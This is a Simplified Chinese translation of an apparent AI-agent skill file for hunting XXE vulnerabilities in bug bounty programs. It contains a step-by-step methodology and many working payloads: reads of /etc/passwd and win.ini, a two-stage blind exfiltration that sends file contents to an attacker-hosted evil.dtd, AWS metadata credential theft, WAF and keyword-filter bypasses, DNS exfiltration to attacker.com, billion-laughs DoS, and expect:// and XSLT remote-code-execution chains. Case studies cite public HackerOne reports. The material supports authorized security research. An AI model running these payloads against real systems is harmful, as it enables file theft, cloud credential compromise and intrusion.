---
name: hunt-xxe
description: Hunting skill for xxe vulnerabilities. Built from 21 cited public bug bounty reports including SVG-upload XXE, Office-doc (PPTX/DOCX) XXE, SOAP XXE, SAML AssertionConsumer XXE, blind OOB XXE via DTD callback, parameter-entity XXE, XXE-to-LFI, XXE-to-SSRF, and XXE-to-RCE chains (Adobe Commerce CosmicSting CVE-2024-34102). Use when hunting XXE on any target — emphasis on OOB-Or-It-Didn't-Happen Gate for blind cases.
sources: github, hackerone_public, assetnote_research, splunk_security
report_count: 21
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-xxe/SKILL.md](../../../../skills/hunt-xxe/SKILL.md)

## 核心目标

XXE 是一种严重等级为关键的漏洞，由于它可以直接导致敏感数据泄露和 SSRF，在漏洞赏金等级中始终位于高支付区间（$5,000–$30,000+）。价值最高的目标：

- **拥有大量 XML 后端集成的大型企业平台**（金融、物流、网约车 API）
- **具备文件读取能力的域名**：`/etc/passwd`、`/etc/shadow`、内部配置文件、AWS 元数据端点
- **共享后端基础设施的子域名**：一个 XXE 端点可以横向到多个域名的内部服务（Uber 曾通过单个入口点影响 26+ 个域名）
- **接受 XML 内容类型的 API 网关**：尤其是那些静默接受 `Content-Type: application/xml` 的 REST API
- **文件上传功能**：服务端的 SVG、DOCX、XLSX、PDF、PPTX 解析器
- **SAML/SSO 端点**：SAML 断言基于 XML，且经常存在漏洞
- **Office/文档处理服务**：任何转换或处理用户提供文档的功能

---

## 攻击面信号

### URL 模式

```
/api/v*/xml
/upload
/import
/parse
/convert
/saml/acs
/sso/saml
/feed
/rss
/sitemap
/webdav
/soap/*
/wsdl
/service.asmx
/xmlrpc
/graphql (multipart with XML)
```

### 请求/响应头

```
Content-Type: application/xml
Content-Type: text/xml
Content-Type: application/soap+xml
Content-Type: multipart/form-data  ← check file upload fields
Accept: application/xml
X-Content-Type-Options: (absent — good sign of loose parsing)
```

### JavaScript 模式（源码侦察）

```javascript
// Look for in JS bundles
XMLSerializer
DOMParser
parseFromString
new ActiveXObject("Microsoft.XMLDOM")
$.parseXML(
xml2js
libxmljs
lxml
```

### 技术栈信号

- **Java 技术栈**：Spring、Struts、JAX-WS，默认 XML 解析器（SAX、DOM）在未显式加固时存在 XXE 漏洞
- **PHP**：`simplexml_load_string()`、`DOMDocument::loadXML()`，在 PHP 8 之前默认存在漏洞
- **Python**：`lxml`、`xml.etree`（默认安全）、`xml.sax`（不安全）
- **Ruby**：旧版 `Nokogiri`、`REXML`
- **Node.js**：`xml2js`、`libxmljs`、`fast-xml-parser`（旧版本）
- **WSDL/SOAP 服务**：始终要测试，遗留 XML 解析几乎必然存在问题
- **文件解析器**：Apache POI（Java）、python-docx、LibreOffice 集成

---

## 分步挖掘方法论

1. **梳理每个 XML 入口点**：使用 Burp Suite 被动扫描器标记所有 XML 内容类型的请求/响应。同时拦截 JSON 端点，手动将 `Content-Type` 替换为 `application/xml` 并附带等价的 XML 正文。

2. **识别文件上传功能**：上传 SVG、DOCX、XLSX，观察服务器是否处理/渲染其内容。这些格式底层往往是 XML。

3. **尝试内联 XXE（经典文件读取）**：用针对 `/etc/passwd` 或 `C:\Windows\win.ini` 的基础实体测试 payload 替换 XML 正文。观察该值是否在响应中被回显。

4. **若无回显，转向盲 OOB**：搭建 OOB 监听器（Burp Collaborator、interactsh 或自托管的 netcat 服务器）。注入指向你回调 URL 的外部实体。确认 DNS/HTTP 命中，以验证解析器正在发起出站连接。

5. **将盲 OOB 升级为文件外带**：使用两阶段 payload：第一个实体加载本地文件，第二个实体通过 HTTP 参数或 DNS 外带将其发出。

6. **测试 SSRF 跳转**：将外部实体指向内部网络地址（`http://169.254.169.254/latest/meta-data/`、`http://10.0.0.1/`、`http://localhost:8080/admin`）。观察响应时序或错误信息的差异。

7. **测试所有共享同一后端的子域名**：如果一个子域名存在漏洞，系统地枚举并测试所有其他子域名。共享后端基础设施意味着共享漏洞。

8. **测试参数级注入**：某些端点只解析特定的 XML 节点。将实体注入到每个元素值、属性值，甚至元素名中。

9. **测试基于错误的泄露**：如果 OOB 被阻止，触发 XML 解析错误，使错误信息中包含返回给客户端的文件内容。

10. **记录完整的利用链**：演示：文件读取 → SSRF → 内部服务访问 → 记录哪些内部域名/IP 可达。

---

## Payload 与检测模式

### 通过复用本地 DTD 实现基于错误的外带（零网络出口）

当 `file://` 出站和外部 DTD 获取都被阻止时，引用磁盘上已有的 DTD，并重定义它的某个内部实体，使目标文件内容在解析错误中泄露：

```xml
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; err SYSTEM &#x27;file:///nonexist/%file;&#x27;>">
    %eval; %err;'>
  %local_dtd; ]>
```

需要零网络出口。本地 DTD 路径因发行版而异（yelp/docbookx 较为常见），需要枚举。（PortSwigger：通过复用本地 DTD 实现 XXE。）

### 经典带内文件读取

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>
```

### Windows 等价写法

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<root><data>&xxe;</data></root>
```

### 盲 OOB：DNS/HTTP 回调

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://YOUR.BURPCOLLABORATOR.net/xxe-test">
]>
<root><data>&xxe;</data></root>
```

### 盲 OOB：通过参数实体进行文件外带（两阶段）

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://YOUR-SERVER/evil.dtd">
  %dtd;
]>
<root><data>trigger</data></root>
```

**evil.dtd（托管在攻击者服务器上）：**

```xml
<!ENTITY % all "<!ENTITY send SYSTEM 'http://YOUR-SERVER/?data=%file;'>">
%all;
```

### 通过 XXE 实现 SSRF（AWS 元数据）

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root><data>&ssrf;</data></root>
```

### SVG XXE（用于文件上传端点）

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg width="512px" height="512px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="14" x="0" y="16">&xxe;</text>
</svg>
```

### DOCX/XLSX XXE：注入到 `[Content_Types].xml` 或 `word/document.xml`

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<Types xmlns="..."><Default Extension="rels" ContentType="&xxe;"/></Types>
```

### Content-Type 替换（JSON 转 XML）

```bash
# Original JSON request
curl -X POST https://target.com/api/endpoint \
  -H "Content-Type: application/json" \
  -d '{"user":"test"}'

# Converted to XML for XXE testing
curl -X POST https://target.com/api/endpoint \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://COLLABORATOR.net">]><user>&xxe;</user>'
```

### 用于源码审查的 Grep 模式

```bash
# PHP
grep -rn "simplexml_load_string\|DOMDocument\|xml_parse\|loadXML\|SimpleXMLElement" .

# Java
grep -rn "DocumentBuilder\|SAXParser\|XMLReader\|XMLInputFactory\|TransformerFactory" .

# Python
grep -rn "lxml\|xml.sax\|parseString\|fromstring\|etree.parse" .

# Look for missing hardening
grep -rn "FEATURE_EXTERNAL_GENERAL_ENTITIES\|setExpandEntityReferences\|setFeature.*false" .
```

---

## 常见根因

1. **默认解析器配置**：Java 的 `DocumentBuilderFactory`、PHP 的 `DOMDocument` 和 Python 的 `lxml` 默认都支持外部实体。开发者使用它们时没有阅读安全文档。

2. **框架升级但未重新进行安全审查**：旧版本的 Spring、Struts 及类似框架默认启用 XXE；开发者在库变更时没有重新审计 XML 处理。

3. **隐藏的 XML 消费**：开发者在 API 层接受 JSON 但在内部转换为 XML，或使用库（Apache POI、python-docx）处理上传文件，却没意识到这些格式是 XML 容器。

4. **从 StackOverflow 复制粘贴代码**：网上的 XML 解析示例很少包含禁用实体的配置。开发者将最小可运行示例直接复制到生产环境。

5. **SAML/SSO 库配置错误**：SSO 集成常将 XML 解析交给启用了 XXE 的第三方库；开发者假设"库会处理安全问题"。

6. **非主要内容类型的测试缺口**：QA 对 JSON API 进行了大量测试；XML 代码路径因次要或遗留属性而几乎没有安全测试。

7. **微服务间 XML 消息传递**：内部服务间通信使用 XML（SOAP、自定义 schema），被视为"可信内部"问题，绕过了安全审查。

---

## 绕过技术

### 防御：关键词黑名单（`ENTITY`、`DOCTYPE`、`SYSTEM`）

```xml
<!-- Case variation -->
<!DoCtYpE foo [<!EnTiTy xxe SyStEm "file:///etc/passwd">]>

<!-- Encoding bypass -->
<?xml version="1.0" encoding="UTF-16"?>
(submit the entire payload UTF-16 encoded)

<!-- Parameter entity instead of general entity -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com"> %xxe;]>
```

### 防御：外部实体获取被禁用（file:// 被阻止）

```xml
<!-- Try alternative URI schemes -->
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY xxe SYSTEM "netdoc:///etc/passwd">       <!-- Java -->
<!ENTITY xxe SYSTEM "jar:file:///etc/passwd!/">   <!-- Java -->
<!ENTITY xxe SYSTEM "gopher://internal-service:80/_GET%20/">
```

### 防御：WAF 阻止 XXE 模式

```xml
<!-- Chunked transfer encoding to bypass WAF inspection -->
Transfer-Encoding: chunked

<!-- HTTP request splitting with XML payload spread across chunks -->

<!-- Use XML comments to break signatures -->
<!-–- -->DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>

<!-- Nested encoding -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "&#x66;&#x69;&#x6c;&#x65;:///etc/passwd">]>
```

### 防御：网络出口过滤（OOB 被阻止）

```xml
<!-- DNS-only exfiltration (port 53 often allowed) -->
<!ENTITY % data SYSTEM "file:///etc/hostname">
<!ENTITY % send "<!ENTITY exfil SYSTEM 'http://%data;.attacker.com/'>">

<!-- Error-based exfiltration (no outbound needed) -->
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY % error SYSTEM 'file:///notexist/%file;'>">
  %eval; %error;
]>
```

### 防御：Content-Type 校验

```
# Try mismatched Content-Type headers
Content-Type: application/json; charset=xml
Content-Type: application/xml+json
# Or simply omit Content-Type and let the server sniff
```

### 防御：输入长度限制

```xml
<!-- Use billion laughs to test parser limits, and use short file paths -->
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;">
]>
<!-- Escalate to demonstrate DoS if XXE file-read is patched -->
```

---

## 解析器生态漏洞矩阵

经典的 XXE payload（`<!ENTITY xxe SYSTEM "file://...">`）在 2026 年并非普遍可利用。自 2018-2024 年以来，大多数主流语言生态已经加固了默认 XML 解析器。在投入时间进行 XXE 之前先对目标技术栈进行指纹识别，有时解析器已经安全，该漏洞类别并不适用。

| 生态 / 解析器                                                           | 对 SYSTEM 实体的默认行为                                                                          | 默认存在漏洞？                                                                                         |
| ----------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------ |
| Java SAX / DOM（未禁用外部实体的 `XMLInputFactory`）                    | 展开 SYSTEM file://                                                                               | **是**                                                                                                 |
| Java JAXB / JAX-WS（旧版 Spring）                                       | 展开                                                                                              | **是**                                                                                                 |
| 带 `LIBXML_NOENT` 标志的 PHP `DOMDocument`                              | 展开 SYSTEM                                                                                       | **是**                                                                                                 |
| 带 `LIBXML_NOENT` 的 PHP `simplexml_load_*`                             | 展开                                                                                              | **是**                                                                                                 |
| 显式设置 `XmlResolver` 的 .NET `XmlDocument`                            | 展开                                                                                              | **是**                                                                                                 |
| 设置 `DtdProcessing=Parse` + 显式设置 `XmlResolver` 的 .NET `XmlReader` | 展开                                                                                              | **是**（自 .NET 4.5.2 起默认为 `DtdProcessing.Prohibit`，对任何 DOCTYPE 都抛出异常，现代默认是安全的） |
| Python `xml.etree.ElementTree` ≥ 3.7.1                                  | SYSTEM 被禁用                                                                                     | 否                                                                                                     |
| Python `lxml`（已验证 6.x；可能 ≥ 5.x）                                 | 即使 `resolve_entities=True` 也会丢弃 SYSTEM 文件内容；当 `no_network=False` 时仍可能发起网络请求 | 文件读取方面为否（已在 6.1.0 上本地验证，参见 `docs/verification/phase2g-saml-mfa-xxe.md`）            |
| Python `xml.dom.minidom`                                                | 当前版本默认安全                                                                                  | 否                                                                                                     |
| Python `defusedxml.lxml`                                                | 已禁用                                                                                            | 否                                                                                                     |
| Ruby Nokogiri 默认配置                                                  | 已禁用                                                                                            | 否                                                                                                     |
| 带 `Nokogiri::XML::ParseOptions::DTDLOAD` 的 Ruby Nokogiri              | 展开                                                                                              | **是**                                                                                                 |
| Apache Struts（旧版）                                                   | 常常展开                                                                                          | **是**                                                                                                 |
| 嵌入式 IoT / 工业 XML 处理器（固件）                                    | 经常存在漏洞                                                                                      | **是**                                                                                                 |
| 会重新解析用户内容的 Microsoft Office OOXML 处理器                      | 某些遗留路径存在漏洞                                                                              | **是**                                                                                                 |

**要查找的指纹信号：**

- `Server: Apache Tomcat`、`X-Powered-By: Servlet` → Java 后端 → **很可能为是**
- `X-Powered-By: PHP/...` + 摄取 XML 的端点 → 如果应用使用 `DOMDocument`，**很可能为是**
- `Server: Microsoft-IIS` 且带有 `.aspx` 和 XML SOAP → 在遗留代码上**很可能为是**
- 服务器没有给出可识别信息 + 端点接受 XML → **先用 `&hello;` 探测**；如果内联实体被展开，升级到 SYSTEM。如果内联实体也无法展开，解析器可能已加固，转向其他方向。

**严重性前置闸门：** 在声称某候选端点存在 XXE 之前，运行内联实体探测（`<!ENTITY hello "world!">`，然后在节点中放 `&hello;`）。如果 `hello!` 没有回显，说明解析器级别的实体展开已被禁用，SYSTEM file:// 也不会生效。不要在已加固的解析器上浪费精力。

---

## Gate 0 验证

在撰写报告之前，回答全部三个问题：

1. **攻击者现在能做什么？**
   - 你能在响应中展示 `/etc/passwd` 或 `win.ini` 的内容吗？或者能演示一个已确认的 OOB 回调，且文件内容已传输到你的服务器？或者能访问内部 SSRF 端点（元数据、内部管理后台）？

2. **受害者会失去什么？**
   - 必须识别出具体的敏感数据：内部凭据、AWS IAM 密钥、包含数据库密码的应用配置文件、PII 或内部网络拓扑。仅"解析器发起了一次 DNS 请求"不足以说明问题，必须升级到演示实际数据暴露或内部访问。

3. **能否在 10 分钟内从零复现？**
   - 你必须有一条 `curl` 命令或 Burp repeater 请求，研判工程师可以针对生产目标运行并在 10 分钟内看到影响，且对漏洞参数和端点毫无歧义。

---

## 真实影响示例

### 场景 A：单个端点 → 26 个域名被攻陷（Uber 规模）

一名测试人员在某个 Uber 子域名上发现了一个 XML 解析端点。后端使用存在漏洞的解析器处理 XML，服务器向攻击者控制的基础设施发起出站 HTTP 请求（盲 OOB）。由于存在漏洞的 XML 处理服务是共享的内部微服务，同一漏洞可通过 26+ 个不同的面向公众的域名访问，它们全部共享后端。单个 payload 即可读取 `/etc/passwd`、内部配置文件并访问 AWS 元数据端点，实际上提供了可在整个基础设施中复用的凭据。

**业务影响**：生产域名舰队中多数域名的完整内部服务沦陷；可能发生凭据窃取和横向移动。

### 场景 B：文档上传 → 本地文件读取（Twitter 规模平台）

攻击者将精心构造的 XML 基础文档（例如 SVG 或 Office 格式）上传到某大型社交平台的文档处理功能。服务端解析器处理内嵌的 DTD 和外部实体引用，在解析输出或错误信息中返回本地文件内容。攻击者可以读取包含数据库连接字符串、内部 API 密钥的应用配置文件，以及可能存储在同一文件系统上的私有用户数据。

**业务影响**：通过一个本用于无害文件上传的功能暴露生产密钥（数据库凭据、API 密钥）；除普通用户账户外无需任何认证绕过。

### 场景 C：JSON API → 隐藏的 XML 解析器 → SSRF 访问内部服务

某个名义上接受 JSON 的 REST API 端点被发现也会解析以 `application/xml` 提交的请求。底层服务使用未打补丁的 Java `DocumentBuilderFactory` 将 XML 转换为内部格式。通过注入指向 `http://10.0.0.x` 地址段的 SYSTEM 实体，测试人员可以探测内部服务、访问未认证的内部管理面板，并获取包含临时 IAM 凭据的 AWS 实例元数据，而这一切只需一次仅要求有效会话 token 的 API 调用。

**业务影响**：通过单次已认证 API 调用实现完整的 AWS 凭据沦陷，使权限从应用层用户提升为云基础设施管理员。

---

## 已公开报告引用（回填 +6，2016-2024）

以下真实且经验证的漏洞赏金 / 协调披露案例扩展了本技能。其中三个案例（#7、#9、#10）必须进行 OOB 验证（盲测），它们交叉引用了 `hunt-ssrf` 的 OOB-Or-It-Didn't-Happen 闸门，没有 Collaborator/interactsh 回调就不能声明。

5. **Mail.ru：Pulse RSS/Atom 源 XXE（文件读取）**（[H1 #505947](https://hackerone.com/reports/505947)）
   - 子类：直接文件读取 XXE（带内）
   - Payload：在 RSS 源正文中放入 `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`，通过 `<title>&xxe;</title>` 在响应中回显
   - 根因：pulse.mail.ru 的 RSS/Atom 摄取调用了启用了 `external general entities` 的 XML 解析器
   - 年份：2019，**$6,000**

6. **Twitter：sms-be-vip.twitter.com SOAP/SXMP servlet XXE**（[H1 #248668](https://hackerone.com/reports/248668)）
   - 子类：SOAP XXE（cloudhopper SXMP servlet），通过 HTTP 回调**和**回显的文件读取确认
   - Payload：在 SXMP 请求正文中串联 `<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://attacker/x.dtd"> %ext;]>`
   - 根因：Cloudhopper SXMP servlet 使用默认 JAXP 设置解析入站 XML（实体被解析）
   - 年份：2017，**$10,080**（经典 SOAP-XXE 参考案例）

7. **Zivver：SVG 头像上传 XXE → SSRF**（[H1 #897244](https://hackerone.com/reports/897244)）
   - 子类：SVG 上传 XXE，OOB 确认，串联到 SSRF
   - Payload：带有 `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><text>&xxe;</text>` 的 SVG
   - 根因：服务器使用解析外部实体的 XML 解析器为上传的 SVG 生成缩略图；未关闭实体解析器
   - 年份：2020，Zivver 当时没有付费项目

8. **Open-Xchange：通过 PowerPoint（.pptx）导入实现的盲 XXE**（[H1 #334488](https://hackerone.com/reports/334488)）
   - 子类：Office 文档 XXE（PPTX = XML 部件的 ZIP 包），需要 OOB 验证
   - Payload：修改 .pptx ZIP 包内的 `ppt/slides/slide1.xml`，加入 `<!DOCTYPE x [<!ENTITY % a SYSTEM "http://attacker/d.dtd"> %a;]>`；外部 DTD 串联参数实体通过 HTTP 外带 `file:///etc/passwd`
   - 根因：PowerPoint 解析器在禁用实体解析之前预先渲染了 OOXML 容器中的 XML 部件
   - 年份：2018，**$2,000**

9. **Uber：ubermovement.com 上的盲 OOB XXE**（[H1 #154096](https://hackerone.com/reports/154096)）
   - 子类：盲 OOB XXE（第三方供应商产品），需要 OOB 验证
   - Payload：`<!DOCTYPE r [<!ENTITY ping SYSTEM "http://attacker.example/">]><search><q>&ping;</q></search>`
   - 根因：Movement 供应商技术栈中的通用 XML 端点接受 XML 并解析系统实体；无法外带数据（沙箱限制），只能进行盲 ping
   - 年份：2016，**$500**

10. **Adobe Commerce / Magento："CosmicSting" CVE-2024-34102**（[Assetnote 文章](https://www.assetnote.io/resources/research/why-nested-deserialization-is-harmful-magento-xxe-cve-2024-34102)）
    - 子类：XXE 到 RCE（嵌套反序列化 → Laminas 请求正文中的 XXE），现代、已在野利用
    - Payload：REST API JSON 请求中的嵌套 `simplexml_load_string()` 触及 `<!DOCTYPE r [<!ENTITY % d SYSTEM "http://attacker/x.dtd"> %d;]>`；外部 DTD 读取 `app/etc/env.php`（管理员加密密钥）并回传；该密钥可伪造管理员 token → RCE
    - 根因：`Laminas\Http\PhpEnvironment\Request` 在攻击者控制的正文上反序列化 `simplexml_load_string`，没有 `LIBXML_NOENT` 保护
    - 年份：2024，Adobe 的 HackerOne 赏金已支付，CVSS 9.8

---

## 相关技能与链路

- **`hunt-ssrf`**：一旦发现解析器会获取外部实体，XXE 就等同于带 XML 语法的 SSRF。链路原语：盲 XXE OOB `<!ENTITY % x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/role">`，通过参数实体 DTD 回调外带 AWS IMDS 凭据，再串联 STS AssumeRole 链路。当纯 SSRF 被过滤器阻止时，通过 `libxml2` 的 XXE 使用 `gopher://` 仍可访问 Redis/SMTP。
- **`hunt-file-upload`**：XXE 最常隐藏在会静默解析 XML 的文件上传功能中（DOCX/XLSX/PPTX、SVG、GPX、KML、OOXML、SOAP 附件）。链路原语：上传带有恶意 `[Content_Types].xml` 的 DOCX，其中包含参数实体 DTD，通过服务端运行的文档解析器 OOB 读取 `/etc/passwd` / `web.config` / `.aws/credentials`。
- **`hunt-rce`**：XXE → RCE 少见但确实存在，涉及 PHP（`expect://`）、Java（带有 `<xsl:script>`/Xalan 的 XSLT 扩展）以及旧版 XmlSpy/SAXON 部署。链路原语：Java 端点中的 XXE 使用存在漏洞的 XSLT 处理器 → `<xsl:value-of select="rt:exec(rt:getRuntime(),'id')"/>` → RCE；或者启用 `expect://id` 流包装器的 PHP XXE → 直接 RCE。
- **`hunt-sharepoint`**：本地部署的 SharePoint/Exchange/IIS 技术栈在 SOAP/CSOM/EWS 端点上有长期的 XXE 历史。链路原语：`_vti_bin/*.asmx` 或 EWS SOAP 中的匿名 XXE → 读取 `web.config` → 恢复 `<machineKey>` → ViewState 反序列化 → RCE（与 ToolShell 相邻的前置条件）。
- **`security-arsenal`**：查阅 XXE payload 树：标准 SYSTEM 文件读取、参数实体 OOB DTD 模式（使盲 XXE 生效的 `%` 间接引用）、用于二进制安全读取的 `php://filter/convert.base64-encode/resource=`、DOCTYPE 被阻止时的 XInclude（`<xi:include href=...>`）、用于 DoS 的 billion-laughs/quadratic-blowup，以及 Java 特有的 `jar://` / `netdoc://` 包装器。
- **`triage-validation`**：应用可复现性 + 严重性前置闸门。仅触发 OOB DNS 回调而没有数据外带的 XXE 属于低 / 中等级别（"该解析器会获取实体"的信息泄露），不是关键级别。关键级别需要文件读取或内部 HTTP 的证据：在报告中展示实际的 `/etc/passwd` 内容或 IMDS JSON 响应。
